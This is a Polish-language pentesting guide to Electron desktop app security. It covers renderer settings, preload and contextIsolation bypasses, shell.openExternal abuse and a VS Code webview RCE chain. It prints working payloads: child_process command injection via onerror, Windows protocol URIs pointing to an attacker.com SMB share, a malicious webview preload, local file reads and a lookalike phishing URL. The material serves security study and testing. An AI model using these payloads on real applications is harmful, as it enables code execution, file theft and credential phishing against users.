# <span class="translation-source-anchor" id="electron-desktop-apps"></span>Aplikacje desktopowe Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Wprowadzenie

Electron łączy główny proces **Node.js** z podwyższonymi uprawnieniami z procesami renderującymi **Chromium**. Electron nie jest przeglądarką internetową: kod aplikacji może celowo udostępniać możliwości takie jak dostęp do systemu plików i powłoki, dlatego wczytywanie niezaufanych treści wymaga staranniejszego wyznaczenia granic bezpieczeństwa niż w przypadku zwykłej strony internetowej.<sup>[[21]](#references)</sup>

Kod aplikacji Electron jest często pakowany w archiwum `.asar`. Rozpakuj je przed przeglądem kodu źródłowego:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Plik `package.json` aplikacji wskazuje jej główny punkt wejścia. Ten plik zwykle tworzy okna renderera i ustawia ich istotne dla bezpieczeństwa opcje `webPreferences`.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron ma dwa główne typy procesów:

- Proces główny (ma pełny dostęp do NodeJS)
- Proces renderujący (ze względów bezpieczeństwa powinien mieć ograniczony dostęp do NodeJS)

![Aplikacje desktopowe Electron — wprowadzenie: proces renderujący (ze względów bezpieczeństwa powinien mieć ograniczony dostęp do NodeJS)](<../../images/image (182).png>)

**Proces renderujący** to okno przeglądarki, które wczytuje plik:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

**Proces główny** konfiguruje każdy proces renderujący, zwykle podczas tworzenia `BrowserWindow`. Bezpieczne ustawienia zmniejszają prawdopodobieństwo, że przejęcie procesu renderującego doprowadzi do wykonania kodu natywnego, ale nie sprawiają, że niezaufana treść staje się z natury bezpieczna.<sup>[[21]](#references)[[22]](#references)</sup>

Sprawdź co najmniej te ustawienia procesu renderującego:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** ma domyślnie wartość `false`. Włączenie tej opcji daje kodowi JavaScript w procesie renderującym dostęp do interfejsów API Node.js, a także wyłącza sandbox tego procesu.
- **`contextIsolation`** ma domyślnie wartość `true`. Oddziela kontekst JavaScript strony od kontekstu używanego przez skrypty preload i wewnętrzne mechanizmy Electrona.
- **`preload`** nie ma domyślnie określonej ścieżki. Skonfigurowany skrypt preload uruchamia się przed skryptami strony i może udostępniać interfejsy API o ściśle ograniczonym zakresie za pośrednictwem `contextBridge`.
- **`sandbox`** ma domyślnie wartość `true` od wersji Electron 20. Ogranicza dostęp procesu renderującego do zasobów systemu operacyjnego; ustawienie `nodeIntegration: true` wyłącza go.
- **`nodeIntegrationInWorker`** ma domyślnie wartość `false` i steruje integracją z Node.js w Web Workers.
- **`nodeIntegrationInSubFrames`** ma domyślnie wartość `false`.
  - Jeśli **`nodeIntegration`** jest **włączone**, umożliwia to korzystanie z **interfejsów API Node.js** na stronach internetowych **ładowanych w ramkach iframe** w aplikacji Electron.
  - Jeśli **`nodeIntegration`** jest **wyłączone**, skrypty preload będą ładowane w ramce iframe

Przykład konfiguracji:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Niektóre **payloady RCE** z [tego źródła](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Obsługa wyskakujących okien w osadzonych podglądach

Gdy aplikacja Electron osadza kod HTML umożliwiający wykonywanie skryptów i modyfikuje `window.open` tylko w podglądzie, nowo utworzona ramka potomna może nadal udostępniać niezmodyfikowane API wyskakujących okien. W opisanym przypadku klienta ChatGPT Classic takie wywołanie otworzyło wyskakujące okno bez interakcji użytkownika. Problem dotyczył tego konkretnego klienta, a podgląd został później poprawiony. Wymagania dotyczące sandboxa i przykład znajdziesz w opisie [techniki otwierania wyskakujących okien za pomocą ramki potomnej](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper).<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Przechwytywanie ruchu

Zmodyfikuj konfigurację start-main i dodaj użycie serwera proxy, na przykład:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Statyczne śledzenie granicy między ASAR a kodem natywnym za pomocą REA

**REA** może odczytać archiwum ASAR lub katalog rozpakowanej aplikacji bez uruchamiania jej kodu startowego JavaScript. Graf aplikacji tworzony przez REA obejmuje punkty wejścia pakietu, moduły dołączone do pakietu, ustawienia `BrowserWindow` i preload, elementy udostępniane przez `contextBridge`, rejestracje IPC, żądania załadowania natywnych modułów dodatkowych oraz tożsamości wynikające z map źródłowych. Stanowi to punkt wyjścia do prześledzenia uprawnionej funkcji udostępnionej procesowi renderer aż do jej obsługi w procesie głównym.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

W przypadku dosłownego ciągu cechy przekaż cały rekord Evidence jako `application` i zastąp seed wartością zaobserwowaną w aplikacji docelowej:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Ten sam przepływ pracy `trace_application_feature` przyjmuje również jako punkt wyjścia zaobserwowany dosłowny element API, kanał IPC lub moduł. Sprawdź wynikową ścieżkę obsługi, potencjalne miejsca walidacji i przekazanie sterowania do kodu natywnego względem zwróconych lokalizacji w kodzie źródłowym. Wywołanie `invoke` w procesie renderującym można powiązać tylko z jednym jednoznacznym kandydatem `ipcMain.handle`/`handleOnce` używającym dokładnie tego samego dosłownego kanału; `send` analogicznie wymaga jednego jednoznacznego kandydata `ipcMain.on`/`once`/`addListener`. Dynamiczne lub zduplikowane handlery pozostają nierozstrzygnięte. Żądany element modułu `.node` nie jest zweryfikowaną funkcją eksportowaną z kodu natywnego; przed wyciągnięciem takiego wniosku pasujące dane dowodowe z Hoppera/Ghidry muszą dotyczyć artefaktu o tym samym skrócie. Statyczna osiągalność również nie dowodzi, że dana ścieżka została wykonana.<sup>[[24]](#references)[[25]](#references)</sup>

Informacje o granicy zaufania między procesem renderującym a procesem głównym oraz o walidacji w handlerze znajdziesz w [RCE przez IPC przy contextIsolation w Electronie](electron-contextisolation-rce-via-ipc.md).

Informacje o dalszej analizie kodu natywnego powiązanego z dostawcą znajdziesz w [Narzędziach do inżynierii wstecznej i podstawowych metodach](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Powierzchnia ataku mechanizmu automatycznych aktualizacji Electrona

Informacje o integralności źródła wydań, wycofywaniu wersji, pomyłkach dotyczących podpisanych kanałów i podatnościach TOCTOU w plikach tymczasowych znajdziesz w [Granicach zaufania mechanizmu automatycznych aktualizacji Electrona](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Lokalne wstrzykiwanie kodu w Electronie

Jeśli masz możliwość lokalnego zapisu lub instrumentacji zainstalowanej aplikacji, informacje o ścieżkach przez ASAR/proces główny i migawki V8, a także odnośniki dotyczące poszczególnych systemów operacyjnych znajdziesz w [Lokalnym wstrzykiwaniu kodu w Electronie i modyfikowaniu migawek](electron-local-code-injection-and-snapshot-tampering.md).

## RCE: XSS + nodeIntegration

Jeśli **nodeIntegration** jest ustawione na **on**, kod JavaScript strony internetowej może łatwo korzystać z funkcji Node.js, wywołując `require()`. Na przykład aplikację Kalkulator w systemie Windows można uruchomić w następujący sposób:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Skrypt wskazany w tym ustawieniu jest w**czytywany przed innymi skryptami w procesie renderera**, więc ma **nieograniczony dostęp do interfejsów API Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Dlatego skrypt może udostępniać stronom funkcje Node.js:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Jeśli `contextIsolation` jest włączone, to nie zadziała**

## RCE: XSS + contextIsolation

_**contextIsolation**_ wprowadza **oddzielne konteksty dla skryptów strony internetowej i wewnętrznego kodu JavaScript Electrona**, dzięki czemu wykonywanie kodu JavaScript w jednym kontekście nie wpływa na drugi. Jest to funkcja niezbędna do wyeliminowania możliwości RCE.

Jeśli konteksty nie są odizolowane, atakujący może:

1. Wykonać **dowolny kod JavaScript w procesie renderującym** (przez XSS lub przejście do zewnętrznej witryny)
2. **Nadpisać wbudowaną metodę** używaną w kodzie preload lub wewnętrznym kodzie Electrona własną funkcją
3. **Wywołać** użycie **nadpisanej funkcji**
4. Uzyskać RCE?

Wbudowane metody można nadpisać w dwóch miejscach: w kodzie preload lub wewnętrznym kodzie Electrona:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Obejście zdarzenia kliknięcia

Jeśli po kliknięciu linku stosowane są ograniczenia, możesz je obejść, **klikając środkowym przyciskiem myszy** zamiast zwykłym kliknięciem lewym przyciskiem.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE przez shell.openExternal

Więcej informacji o tych przykładach znajdziesz na stronach [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) i [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Podczas wdrażania aplikacji desktopowej Electron kluczowe jest poprawne skonfigurowanie ustawień `nodeIntegration` i `contextIsolation`. Wiadomo, że przy takich ustawieniach można skutecznie zapobiec **zdalnemu wykonaniu kodu (RCE) po stronie klienta** poprzez ataki na skrypty preload lub natywny kod Electron w procesie głównym.

Gdy użytkownik korzysta z linków lub otwiera nowe okna, wyzwalane są określone procedury obsługi zdarzeń, które mają kluczowe znaczenie dla bezpieczeństwa i działania aplikacji:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Te listenery są **nadpisywane przez aplikację desktopową**, aby realizować jej własną **logikę biznesową**. Aplikacja ocenia, czy odnośnik, do którego następuje nawigacja, powinien zostać otwarty w niej samej, czy w zewnętrznej przeglądarce internetowej. Decyzja ta jest zwykle podejmowana przez funkcję `openInternally`. Jeśli funkcja zwróci `false`, oznacza to, że odnośnik powinien zostać otwarty zewnętrznie za pomocą funkcji `shell.openExternal`.

**Oto uproszczony pseudokod:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Zalecenia dotyczące bezpieczeństwa Electron JS odradzają przekazywanie niezaufanych treści do funkcji `openExternal`, ponieważ za pośrednictwem różnych protokołów może to prowadzić do RCE. Systemy operacyjne obsługują różne protokoły, które mogą umożliwiać RCE. Szczegółowe przykłady i dalsze wyjaśnienia na ten temat znajdują się w [tym materiale](https://positive.security/blog/url-open-rce#windows-10-19042), który zawiera przykłady protokołów systemu Windows pozwalających wykorzystać tę podatność.<sup>[[10]](#references)</sup>

W systemie macOS funkcję `openExternal` można wykorzystać do wykonania dowolnych poleceń, na przykład przez wywołanie `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Przykłady wykorzystania protokołów systemu Windows obejmują:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + podatne IPC skryptu preload + shell.openExternal

Tę podatność opisano **[w tym raporcie](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** to **przestarzała funkcja**, która umożliwia korzystanie z **NodeJS** w **procesie renderującym**. Należy ją wyłączyć, ponieważ pozwala załadować skrypt w kontekście preload, na przykład:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Zatem atakujący, któremu udałoby się załadować dowolną stronę, mógłby użyć tego tagu, aby **załadować dowolny skrypt preload**.

Następnie wykorzystano ten skrypt preload do wywołania **podatnej usługi IPC (`skype-new-window`)**, która wywoływała **`shell.openExternal`**, aby uzyskać RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Odczytywanie plików wewnętrznych: XSS + contextIsolation

**Wyłączenie `contextIsolation` umożliwia używanie znaczników `<webview>`**, podobnych do `<iframe>`, do odczytywania lokalnych plików i wykradania ich zawartości. Podany przykład pokazuje, jak wykorzystać tę podatność do odczytania zawartości plików wewnętrznych:<sup>[[2]](#references)</sup>

![RCE: webviewTag + podatny preload IPC + shell.openExternal - Odczytywanie plików wewnętrznych: XSS + contextIsolation: Wyłączenie contextIsolation umożliwia używanie znaczników, podobnych do innych znaczników, do...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Ponadto przedstawiono inną metodę **odczytywania pliku wewnętrznego**, która wskazuje na krytyczną podatność aplikacji desktopowej Electron umożliwiającą odczyt lokalnych plików. Polega ona na wstrzyknięciu skryptu w celu wykorzystania podatności aplikacji i wykradzenia danych:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + stary Chromium**

Jeśli wersja **Chromium** dołączona do aplikacji jest stara i ma znane podatności, może być możliwe ich wykorzystanie i przekształcenie XSS w RCE.<sup>[[20]](#references)</sup>\
Przykład można znaleźć w tym **opisie**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing przez XSS dzięki obejściu wyrażenia regularnego dla wewnętrznych adresów URL**

Jeśli znajdziesz XSS, ale **nie możesz doprowadzić do RCE ani wykraść wewnętrznych plików**, nadal możesz spróbować **wykraść dane uwierzytelniające za pomocą phishingu**.<sup>[[1]](#references)</sup>

Najpierw przeanalizuj kod frontendu, aby ustalić, co się dzieje po otwarciu nowego adresu URL:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Wywołanie **`openInternally`** decyduje, czy link do platformy otworzy się w **oknie aplikacji desktopowej**, czy zasób zewnętrzny otworzy się w przeglądarce systemowej.

Jeśli da się obejść wyrażenie regularne listy dozwolonych adresów URL używane przez tę funkcję — na przykład dlatego, że kropki w nazwie hosta nie zostały poprzedzone znakami ucieczki — atakujący może wykorzystać XSS do otwarcia przekonującego monitu o podanie danych uwierzytelniających w infrastrukturze, którą kontroluje:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Protokół `file://`

Jak wspomniano w [przewodniku po bezpieczeństwie Electrona](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), strony uruchomione przez **`file://`** mają szeroki dostęp do plików. W rezultacie **XSS może posłużyć do wczytywania dowolnych plików** z komputera użytkownika. Prawidłowo zaprojektowany **protokół niestandardowy** może ograniczyć dostęp do określonego zestawu plików.<sup>[[21]](#references)</sup>

O odrębnym obejściu ograniczeń dostępu do plików w kontekście workera, dotyczącym podglądów w desktopowych asystentach, przeczytaj w sekcji [granice zaufania w przeglądarce osadzonej w asystencie AI](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Moduł Remote

Moduł Remote w Electronie umożliwia **procesom renderującym dostęp do API procesu głównego**, ułatwiając komunikację wewnątrz aplikacji Electron. Włączenie tego modułu wiąże się jednak ze znacznym ryzykiem dla bezpieczeństwa. Zwiększa powierzchnię ataku aplikacji, czyniąc ją bardziej podatną na luki, takie jak cross-site scripting (XSS).

> [!TIP]
> Chociaż moduł **remote** udostępnia procesom renderującym niektóre API procesu głównego, uzyskanie RCE przez samo wykorzystanie jego komponentów nie jest proste. Komponenty te mogą jednak ujawniać poufne informacje.

> [!WARNING]
> Wiele aplikacji, które nadal korzystają z modułu remote, robi to w sposób, który **wymaga włączenia NodeIntegration** w procesie renderującym, co stanowi **ogromne ryzyko dla bezpieczeństwa**.

Wbudowany moduł `remote` Electrona został uznany za przestarzały, a następnie usunięty; aplikacje, które nadal potrzebują tego modelu, mogą korzystać z osobnego pakietu `@electron/remote`. Ze względu na konsekwencje dla bezpieczeństwa i wydajności należy unikać udostępniania niezaufanym procesom renderującym możliwości podobnych do tych, które zapewnia moduł remote.

Aby używać `@electron/remote`, trzeba go najpierw **zainicjować w procesie głównym**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Proces renderera może następnie importować obiekty z modułu:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

**[Wpis na blogu](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** wskazuje kilka interesujących **funkcji** udostępnianych przez obiekt **`app`** z modułu remote:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Uruchamia ponownie** aplikację przez **zakończenie** bieżącej instancji i **uruchomienie** nowej. Przydaje się przy **aktualizacjach aplikacji** lub istotnych **zmianach stanu**.
- **`app.setAppLogsPath([path])`**  
   - **Określa** lub **tworzy** katalog do przechowywania **logów aplikacji**. Logi można **pobierać** lub **modyfikować** za pomocą **`app.getPath()`** lub **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Rejestruje** bieżący plik wykonywalny jako **domyślny program obsługujący** określony **protokół**. W razie potrzeby można podać **niestandardową ścieżkę** i **argumenty**.
- **`app.setUserTasks(tasks)`**  
   - **Dodaje** zadania do **kategorii Zadania** na **liście szybkiego dostępu** (w systemie Windows). Każde zadanie może określać sposób **uruchamiania** aplikacji lub przekazywane jej **argumenty**.
- **`app.importCertificate(options, callback)`**  
   - **Importuje** **certyfikat PKCS#12** do systemowego **magazynu certyfikatów** (tylko w systemie Linux). Do obsługi wyniku można użyć **funkcji zwrotnej**.
- **`app.moveToApplicationsFolder([options])`**  
   - **Przenosi** aplikację do **folderu Applications** (w systemie macOS). Pomaga zapewnić użytkownikom komputerów Mac **standardową instalację**.
- **`app.setJumpList(categories)`**  
   - **Ustawia** lub **usuwa** **niestandardową listę szybkiego dostępu** w systemie **Windows**. Można określić **kategorie**, aby uporządkować sposób wyświetlania zadań użytkownikowi.
- **`app.setLoginItemSettings(settings)`**  
   - **Konfiguruje**, które **pliki wykonywalne** są uruchamiane podczas **logowania**, wraz z ich **opcjami** (tylko w systemach macOS i Windows).
  
Przykład:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Moduł systemPreferences

**Główne API** do uzyskiwania dostępu do preferencji systemowych i **emitowania zdarzeń systemowych** w Electronie. Metody takie jak **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** i **setUserDefault** **należą do** tego modułu.

**Przykład użycia:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Nasłuchuje** **natywnych powiadomień macOS** za pomocą NSDistributedNotificationCenter.  
* Przed wydaniem **macOS Catalina** można było przechwytywać **wszystkie** rozproszone powiadomienia, przekazując **nil** do CFNotificationCenterAddObserver.  
* Po wydaniu **Catalina / Big Sur** aplikacje działające w sandboxie nadal mogą **subskrybować** **wiele zdarzeń** (na przykład **blokowanie i odblokowywanie ekranu**, **montowanie woluminów**, **aktywność sieciową** itd.), rejestrując powiadomienia **według nazwy**.

### **getUserDefault / setUserDefault**

* **Zapewnia interfejs** do **NSUserDefaults**, który przechowuje preferencje **aplikacji** lub preferencje **globalne** w macOS.
    
* **getUserDefault** może **pobierać** informacje poufne, takie jak **lokalizacje ostatnio używanych plików** lub **położenie geograficzne użytkownika**.
    
* **setUserDefault** może **modyfikować** te preferencje, potencjalnie wpływając na **konfigurację** aplikacji.
    
* W **starszych wersjach Electrona** (przed v8.3.0) **dostępny** był tylko **standardowy zestaw** NSUserDefaults.

## Shell.showItemInFolder

Ta funkcja pokazuje wskazany plik w menedżerze plików. Na platformach i w wersjach, których dotyczy ten problem, taka interakcja **mogła automatycznie uruchomić plik**.

Więcej informacji można znaleźć na stronie [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Polityka bezpieczeństwa treści

Aplikacje Electron powinny mieć **politykę bezpieczeństwa treści (CSP)**, aby **zapobiegać atakom XSS**. **CSP** to **standard bezpieczeństwa**, który pomaga **zapobiegać** **wykonywaniu** **niezaufanego kodu** w przeglądarce.

Zwykle jest **konfigurowana** w pliku **`main.js`** lub w szablonie **`index.html`**, a CSP znajduje się w **znaczniku meta**.

Więcej informacji można znaleźć tutaj:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP webview + zaufanie do postMessage + ładowanie plików lokalnych (VS Code 1.63)

Ten rzeczywisty łańcuch ataku dotyczył Visual Studio Code 1.63 (CVE-2021-43908) i pokazuje, jak pojedynczy atak XSS w webview oparty na treści Markdown może doprowadzić do pełnego RCE, gdy CSP, postMessage i obsługa schematów są nieprawidłowo skonfigurowane. Publiczny PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Przegląd łańcucha ataku
- Pierwszy XSS przez CSP webview: Wygenerowana CSP zawierała `style-src 'self' 'unsafe-inline'`, co pozwalało na wstrzyknięcie kodu za pomocą stylów inline w kontekście `vscode-webview://`. Payload wysyłał żądanie do `/stealID`, aby wyprowadzić extensionId docelowego webview.
- Konstruowanie adresu URL docelowego webview: Użycie ujawnionego identyfikatora do zbudowania `vscode-webview://<extensionId>/.../<publicUrl>`.
- Drugi XSS przez zaufanie do postMessage: Zewnętrzny webview ufał `window.postMessage` bez ścisłego sprawdzania pochodzenia i typu oraz ładował kod HTML atakującego z ustawieniem `allowScripts: true`.
- Ładowanie plików lokalnych przez przepisywanie schematu i ścieżki: Payload przepisywał `file:///...` na `vscode-file://vscode-app/...` i zamieniał `exploit.md` na `RCE.html`, wykorzystując słabą walidację ścieżek do załadowania uprzywilejowanego zasobu lokalnego.
- RCE w kontekście z dostępem do Node: Załadowany kod HTML był wykonywany z dostępnymi API Node, co umożliwiało wykonywanie poleceń systemu operacyjnego.

Przykładowy mechanizm RCE w końcowym kontekście
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Powiązana lektura o problemach z zaufaniem do postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: syntetyczne skróty klawiszowe w webview i deklaratywne mosty poleceń rozszerzeń

W czerwcu 2026 r. ujawniono inny rodzaj ucieczki z webview w VS Code: **niezaufany JavaScript wewnątrz webview notatnika lub podglądu mógł generować syntetyczne globalne skróty klawiszowe**, ponieważ kod preload webview przekazywał dane `keydown` do hosta środowiska pracy, a host traktował je jak rzeczywiste dane wejściowe użytkownika.<sup>[[14]](#references)</sup>

To część dłuższej historii ataków na granice zaufania w IDE, w których treści kontrolowane przez projekt uzyskują dostęp do uprzywilejowanych funkcji edytora.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Naruszenie granicy zaufania

Jeśli webview działający w odrębnej domenie i w sandboxie kopiuje kontrolowane przez atakującego pola zdarzenia klawiatury (`key`, `code`, `keyCode`, modyfikatory, `repeat`) do uprzywilejowanego mostu `postMessage`/portu komunikatów **bez sprawdzenia `event.isTrusted`**, JavaScript wewnątrz webview może uruchamiać skróty klawiszowe środowiska pracy za pomocą:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Jest to szczególnie przydatne, gdy przeglądarka **blokuje syntetyczne wpisywanie tekstu**. Zdarzenia klawiaturowe wywoływane skryptem zwykle **nie mogą wpisywać dowolnego tekstu do elementów HTML `<input>`**, ale nadal uruchamiają skróty, które bezpośrednio obsługują zdarzenia `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Praktyczne sposoby nadużycia

- **Nadużywanie interfejsu przez skróty:** zamiast próbować wpisywać polecenia, należy celować w globalne skróty służące na przykład do akceptowania powiadomień, poruszania się po palecie poleceń, aktywowania przycisku z fokusem lub poruszania się po menu.
- **Przewidywalne monity wymagające uprawnień, wywoływane przez metadane obszaru roboczego:** plik `.vscode/extensions.json` kontrolowany przez zawartość repozytorium może polecać rozszerzenie atakującego i wywołać przewidywalne powiadomienie o instalacji, które można zaakceptować skrótem takim jak `Ctrl+Shift+A`.
